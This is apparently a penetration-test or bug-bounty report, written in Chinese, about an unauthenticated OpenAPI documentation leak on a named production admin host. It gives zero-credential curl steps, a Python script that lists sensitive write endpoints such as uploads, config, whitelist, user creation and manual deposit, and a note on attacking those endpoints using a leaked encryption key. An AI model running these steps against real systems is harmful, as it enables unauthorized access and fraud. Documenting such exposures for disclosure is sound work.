# adadmin.adcs02.top 匿名暴露 ad-system-server 全量 OpenAPI（276 路径）

## 漏洞性质
- 类型：信息泄露 / 未授权 OpenAPI 文档暴露（info-expose / unauth-openapi-exposure）
- 严重度：medium
- 目标：adadmin.adcs02.top（Vite/Vue3/naive-ui 管理前端，Cloudflare 前置），这是区别于 officialadmin 的**第二生产前端实例**
- 后端：ad-system-server 微服务（SpringDoc OpenAPI 3.1.0，前缀 /admin-api/system），经同源 /api 反代到网关

## 前置条件
- 无需任何账号 / token / Cookie / 签名
- 只需能访问 Cloudflare 前置的 adadmin.adcs02.top（本地有代理时 curl 加 -sk）

## 复现步骤（零凭据）
```bash
T=https://adadmin.adcs02.top

# ① 确认独立 admin 前端实例
curl -sk -A "Mozilla/5.0" "$T/" -o idx.html -w "status=%{http_code} size=%{size_download} ct=%{content_type}\n"
# 期望：HTTP/2 200, 4745B, text/html, <title>admin</title>, scripts=/app.config.js?v=... + /assets/index-*.js

# ② 读前端 API base（同源反代确认）
curl -sk "$T/app.config.js"
# 期望：200/355B, window.__PRODUCTION__ADMIN__CONF__={"VITE_GLOB_APP_TITLE":"admin","VITE_GLOB_API_URL":"","VITE_GLOB_API_URL_PREFIX":"/api",...}

# ③ 匿名拉 ad-system-server 全量 OpenAPI（核心）
curl -sk "$T/api/admin-api/system/v3/api-docs" -o system.json \
  -w "status=%{http_code} size=%{size_download} ct=%{content_type}\n"
# 期望：HTTP/2 200, 378340B, application/json
# 头部形如：{"openapi":"3.1.0","info":{"title":"系统服务模块 API","description":"ad-system-server 微服务接口文档"},"servers":[{"url":"/admin-api/system"}],"security":[{"token":[]}],"paths":{...}}

# ④ 提取敏感写接口路径（构造攻击面）
python3 - <<'PY'
import json
d=json.load(open('system.json'))
print('paths:', len(d['paths']))
for p in sorted(d['paths']):
    if any(k in p for k in ('upload','config','whitelist','user','manualDeposit')):
        print(p, '->', list(d['paths'][p]))
PY
```

## 判据
1. `/api/admin-api/system/v3/api-docs` 返回 200 + `application/json`，`info.title` 为「系统服务模块 API」，`servers[0].url=/admin-api/system`，`security=[{"token":[]}]`（文档标注有 token 门，但文档本身匿名可读）。
2. 解析 `paths` 得到 276 条，敏感写接口至少含：
   - `/common/uploadFile`、`/test/upload`、`/website/config/upload`（文件上传）
   - `/config/{addConfig,editConfig}`（配置写入）
   - `/whitelist/{editWhitelist,deleteWhitelist,batchCreateWhitelist}`
   - `/user/{create,editUserPassword}`
   - `/website/user/manualDeposit`（人工充值）
3. 对照点：`GET /actuator/health` 与 `/v3/api-docs` 均返回 `200 text/html 4745B`（SPA index 回落），**不是 actuator JSON**——说明该 host 无独立 actuator 面，泄漏面限于 api-docs。

## 利用价值
文档给出全部路径、HTTP method、参数 schema 与类型，攻击者可直接按 schema 构造请求，配合该前端硬编码的信封加解密密钥（如 AES-256-GCM，密钥常见于 app.config.js / bundle，形如 d406af...bb2a）对写接口（上传/配置/白名单/建用户/人工充值）发起攻击。

## 失败常见原因
- 路径写错：必须是 `/api/admin-api/system/v3/api-docs`；去掉 `/api` 或 module 名写错会 404 或回落 SPA。
- 把 SPA 回落误判为 actuator：`/actuator/health`、`/v3/api-docs` 在此 host 是 200 text/html 4745B 的 SPA index，不是 actuator JSON，属正常回落。
- Cloudflare 挑战：若回包是 CF 挑战页（HTML 无 title=admin），需真实浏览器态或走平台记录代理。